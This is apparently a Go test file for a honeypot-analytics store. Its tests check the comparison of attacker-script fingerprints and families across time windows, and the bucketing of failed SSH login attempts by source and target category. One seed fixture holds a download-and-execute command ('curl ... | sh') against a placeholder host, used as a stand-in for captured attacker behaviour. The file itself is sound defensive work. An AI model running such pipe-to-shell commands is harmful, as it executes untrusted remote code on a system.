package store

import (
	"context"
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/networkshard/shardlure/pkg/models"
)

func researchSeedScript(t *testing.T, s *Store, fp, family string, distinctive bool, firstSeen time.Time) {
	t.Helper()
	d := 0
	if distinctive {
		d = 1
	}
	if _, err := s.db.Exec(`INSERT INTO scripts(fingerprint,normalized,display,command_count,distinctive,family,family_distance,token_count,first_seen,last_seen)
VALUES(?,?,?,3,?,?,0,3,?,?)`, fp, "n", "curl http://example.invalid/x | sh", d, family,
		researchTestTime(firstSeen), researchTestTime(firstSeen)); err != nil {
		t.Fatal(err)
	}
}

func researchSeedSessionScript(t *testing.T, s *Store, session, actor, ip, fp string, seen time.Time, settled bool) {
	t.Helper()
	settledAt := ""
	if settled {
		settledAt = researchTestTime(seen)
	}
	if _, err := s.db.Exec(`INSERT INTO session_scripts(session_id,actor_id,src_ip,line_count,bytes,first_seen,last_seen,updated_at,settled_at,fingerprint)
VALUES(?,?,?,1,10,?,?,?,?,?)`, session, actor, ip, researchTestTime(seen), researchTestTime(seen), researchTestTime(seen), settledAt, fp); err != nil {
		t.Fatal(err)
	}
}

func researchSeedFamily(t *testing.T, s *Store, family string, firstSeen time.Time) {
	t.Helper()
	if _, err := s.db.Exec(`INSERT INTO script_families(family,display,variants,sessions,actors,ips,command_count,distinctive,links,reason,first_seen,last_seen)
VALUES(?,?,?,1,1,1,3,1,0,'r',?,?)`, family, "family", "[]", researchTestTime(firstSeen), researchTestTime(firstSeen)); err != nil {
		t.Fatal(err)
	}
}

func researchTestTime(t time.Time) string { return t.UTC().Format("2006-01-02T15:04:05.000000000Z") }

// The comparison counts only settled exact scripts, separates the two matched
// windows, and drops future/blank-actor/unsent rows. The same fixture exercises
// empty and populated results.
func TestResearchBehaviorComparisonSettledWindows(t *testing.T) {
	s := newTestStore(t, "research-behavior.db")
	ctx := context.Background()
	base := time.Date(2026, 11, 1, 0, 0, 0, 0, time.UTC)
	priorSince, priorUntil := base, base.Add(12*time.Hour)
	currentSince, currentUntil := priorUntil, base.Add(24*time.Hour)

	fpNew := strings.Repeat("a", 64)
	fpReturn := strings.Repeat("b", 64)
	fpRise := strings.Repeat("c", 64)
	fpSteady := strings.Repeat("d", 64)
	fpUnsettled := strings.Repeat("e", 64)
	fpFuture := strings.Repeat("f", 64)
	fpAdmin := strings.Repeat("1", 64)
	for _, fp := range []string{fpNew, fpReturn, fpRise, fpSteady, fpUnsettled, fpFuture, fpAdmin} {
		first := base.Add(-48 * time.Hour)
		if fp == fpNew {
			first = currentSince.Add(time.Hour)
		}
		researchSeedScript(t, s, fp, "fam-"+fp[:1], true, first)
	}
	// fam-new is materialised and starts in the current window, so the family
	// brief can distinguish it from an older returning family.
	researchSeedFamily(t, s, "fam-a", currentSince.Add(time.Hour))
	researchSeedFamily(t, s, "fam-b", base.Add(-48*time.Hour))
	researchSeedFamily(t, s, "fam-c", base.Add(-48*time.Hour))

	researchSeedSessionScript(t, s, "new-1", "cowrie:n1", "198.51.100.1", fpNew, currentSince.Add(time.Hour), true)
	researchSeedSessionScript(t, s, "new-2", "cowrie:n2", "198.51.100.2", fpNew, currentSince.Add(2*time.Hour), true)
	// Returning: observed before the prior window, absent in it, present now.
	researchSeedSessionScript(t, s, "ret-1", "cowrie:r1", "198.51.100.3", fpReturn, currentSince.Add(3*time.Hour), true)
	// Rising prevalence: one prior session, four current sessions.
	researchSeedSessionScript(t, s, "rise-p", "cowrie:p1", "198.51.100.4", fpRise, priorSince.Add(time.Hour), true)
	for i := range 4 {
		suffix := fmt.Sprint(i)
		researchSeedSessionScript(t, s, "rise-c"+suffix, "cowrie:c"+suffix, "198.51.100.5", fpRise, currentSince.Add(time.Duration(i+1)*time.Hour), true)
	}
	// Steady has equal counts and must not be emitted as a change.
	researchSeedSessionScript(t, s, "steady-p", "cowrie:s1", "198.51.100.6", fpSteady, priorSince.Add(2*time.Hour), true)
	researchSeedSessionScript(t, s, "steady-c", "cowrie:s2", "198.51.100.7", fpSteady, currentSince.Add(2*time.Hour), true)
	// Excluded: unsettled, future beyond the requested end, and admin actor.
	researchSeedSessionScript(t, s, "unsettled", "cowrie:u", "198.51.100.8", fpUnsettled, currentSince.Add(4*time.Hour), false)
	researchSeedSessionScript(t, s, "future", "cowrie:f", "198.51.100.9", fpFuture, currentUntil.Add(time.Hour), true)
	researchSeedSessionScript(t, s, "admin", "", "198.51.100.10", fpAdmin, currentSince.Add(5*time.Hour), true)

	got, err := s.ResearchBehaviorComparison(ctx, currentSince, currentUntil, priorSince, priorUntil, 100)
	if err != nil {
		t.Fatal(err)
	}
	if got.Current.Sessions != 8 || got.Prior.Sessions != 2 {
		t.Fatalf("sessions current/prior = %d/%d, want 8/2", got.Current.Sessions, got.Prior.Sessions)
	}
	byFP := map[string]ResearchScriptOccurrence{}
	for _, o := range got.Scripts {
		byFP[o.Fingerprint] = o
	}
	if o := byFP[fpNew]; o.CurrentSessions != 2 || o.PriorSessions != 0 || o.CurrentSources != 2 || !o.FirstSeen.Equal(currentSince.Add(time.Hour)) {
		t.Errorf("new occurrence = %+v", o)
	}
	if o := byFP[fpReturn]; o.CurrentSessions != 1 || o.PriorSessions != 0 || o.FirstSeen.After(priorSince) {
		t.Errorf("returning occurrence = %+v", o)
	}
	if o := byFP[fpRise]; o.CurrentSessions != 4 || o.PriorSessions != 1 || o.CurrentSources != 1 {
		t.Errorf("rising occurrence = %+v", o)
	}
	for _, fp := range []string{fpUnsettled, fpFuture, fpAdmin} {
		if _, ok := byFP[fp]; ok {
			t.Errorf("excluded fingerprint %q was returned", fp)
		}
	}
	var sawNewFamily, sawReturnFamily, sawRiseFamily bool
	for _, f := range got.Families {
		switch f.Family {
		case "fam-a":
			sawNewFamily = f.CurrentSessions == 2
		case "fam-b":
			sawReturnFamily = f.CurrentSessions == 1 && f.PriorSessions == 0
		case "fam-c":
			sawRiseFamily = f.CurrentSessions == 4 && f.PriorSessions == 1
		}
	}
	if !sawNewFamily || !sawReturnFamily || !sawRiseFamily {
		t.Errorf("families missing: new=%v return=%v rise=%v (%+v)", sawNewFamily, sawReturnFamily, sawRiseFamily, got.Families)
	}

	// An empty database must return zero denominators and no rows, not an error.
	empty := newTestStore(t, "research-behavior-empty.db")
	emptyGot, err := empty.ResearchBehaviorComparison(ctx, currentSince, currentUntil, priorSince, priorUntil, 100)
	if err != nil {
		t.Fatal(err)
	}
	if emptyGot.Current.Sessions != 0 || emptyGot.Prior.Sessions != 0 || len(emptyGot.Scripts) != 0 || len(emptyGot.Families) != 0 {
		t.Fatalf("empty comparison = %+v", emptyGot)
	}
	if _, err := empty.db.Exec(`INSERT INTO script_version_carry(session_id,fingerprint) VALUES('s','f')`); err != nil {
		t.Fatal(err)
	}
	rebuilding, err := empty.ResearchBehaviorComparison(ctx, currentSince, currentUntil, priorSince, priorUntil, 100)
	if err != nil || !rebuilding.ScriptRebuild {
		t.Fatalf("rebuild state = %+v, err=%v", rebuilding, err)
	}
}

func TestResearchBehaviorComparisonRejectsOverlap(t *testing.T) {
	s := newTestStore(t, "research-behavior-overlap.db")
	base := time.Date(2026, 11, 1, 0, 0, 0, 0, time.UTC)
	if _, err := s.ResearchBehaviorComparison(context.Background(), base, base.Add(4*time.Hour), base.Add(2*time.Hour), base.Add(6*time.Hour), 10); err == nil {
		t.Fatal("overlapping windows must be rejected")
	}
	if _, err := s.ResearchBehaviorComparison(context.Background(), base.Add(5*time.Hour), base.Add(9*time.Hour), base, base.Add(4*time.Hour), 10); err == nil {
		t.Fatal("a gap between the matched windows must be rejected")
	}
}

// Auth buckets are separated by source, classify target categories without
// returning credentials, count only failed kinds, and stop at the window end.
func TestResearchAuthBucketsSeparatesSourcesAndKinds(t *testing.T) {
	s := newTestStore(t, "research-auth.db")
	ctx := context.Background()
	since := time.Date(2026, 11, 1, 0, 0, 0, 0, time.UTC)
	until := since.Add(time.Hour)
	add := func(session string, source models.Source, kind models.EventKind, ip, user string, at time.Time) {
		t.Helper()
		if err := s.InsertEvent(&models.Event{TS: at, Source: source, Kind: kind, SrcIP: ip, Username: user,
			SessionID: session, ActorID: string(source) + ":" + ip}); err != nil {
			t.Fatal(err)
		}
	}
	add("j1", models.SourceJournal, models.KindFailedPass, "198.51.100.1", "root", since.Add(10*time.Minute))
	add("j2", models.SourceJournal, models.KindFailedPass, "198.51.100.1", "root", since.Add(20*time.Minute))
	add("j3", models.SourceJournal, models.KindInvalidUser, "198.51.100.1", "oracle", since.Add(30*time.Minute))
	add("j4", models.SourceJournal, models.KindFailedKey, "198.51.100.2", "cisco", since.Add(40*time.Minute))
	add("j5", models.SourceJournal, models.KindAccepted, "198.51.100.3", "root", since.Add(50*time.Minute))
	add("c1", models.SourceCowrie, models.KindFailedPass, "203.0.113.9", "admin", since.Add(15*time.Minute))
	// Journal's admin path leaves actor_id blank (the server matcher also
	// excludes configured addresses in the web layer); blank is not a wave.
	if err := s.InsertEvent(&models.Event{TS: since.Add(5 * time.Minute), Source: models.SourceJournal,
		Kind: models.KindFailedPass, SrcIP: "10.0.0.5", Username: "root", SessionID: "admin-blank", ActorID: ""}); err != nil {
		t.Fatal(err)
	}
	add("future", models.SourceJournal, models.KindFailedPass, "198.51.100.4", "root", until.Add(time.Minute))
	add("past", models.SourceJournal, models.KindFailedPass, "198.51.100.5", "root", since.Add(-time.Minute))

	rows, truncated, err := s.ResearchAuthBuckets(ctx, since, until, researchAuthBucketCap)
	if err != nil {
		t.Fatal(err)
	}
	if truncated {
		t.Fatal("small fixture unexpectedly truncated")
	}
	if len(rows) != 4 {
		t.Fatalf("rows = %d, want 4: %+v", len(rows), rows)
	}
	var journal, cowrie int
	byCategory := map[string]ResearchAuthBucket{}
	for _, r := range rows {
		if r.Hour.Before(since) || !r.Hour.Before(until) {
			t.Errorf("out-of-window hour %s", r.Hour)
		}
		switch r.Source {
		case string(models.SourceJournal):
			journal += r.Events
		case string(models.SourceCowrie):
			cowrie += r.Events
		}
		byCategory[r.Source+"|"+r.Category] = r
	}
	if journal != 4 || cowrie != 1 {
		t.Fatalf("events journal/cowrie = %d/%d, want 4/1", journal, cowrie)
	}
	if got := byCategory["journal|privileged"]; got.Events != 2 || got.BadPass != 2 {
		t.Errorf("journal privileged bucket = %+v", got)
	}
	if got := byCategory["journal|database"]; got.Events != 1 || got.BadUsers != 1 {
		t.Errorf("journal database bucket = %+v", got)
	}
	if got := byCategory["journal|network_device"]; got.Events != 1 || got.BadKeys != 1 {
		t.Errorf("journal network_device bucket = %+v", got)
	}
	if got := byCategory["cowrie|privileged"]; got.Events != 1 {
		t.Errorf("cowrie privileged bucket = %+v", got)
	}
	if _, ok := byCategory["journal|accepted"]; ok {
		t.Error("accepted activity must not be counted as failed auth")
	}

	limited, truncated, err := s.ResearchAuthBuckets(ctx, since, until, 2)
	if err != nil {
		t.Fatal(err)
	}
	if len(limited) != 2 || !truncated {
		t.Fatalf("limit=2: rows=%d truncated=%v", len(limited), truncated)
	}
	empty, _, err := s.ResearchAuthBuckets(ctx, since.Add(2*time.Hour), until.Add(2*time.Hour), researchAuthBucketCap)
	if err != nil || len(empty) != 0 {
		t.Fatalf("empty auth window: rows=%d err=%v", len(empty), err)
	}
}
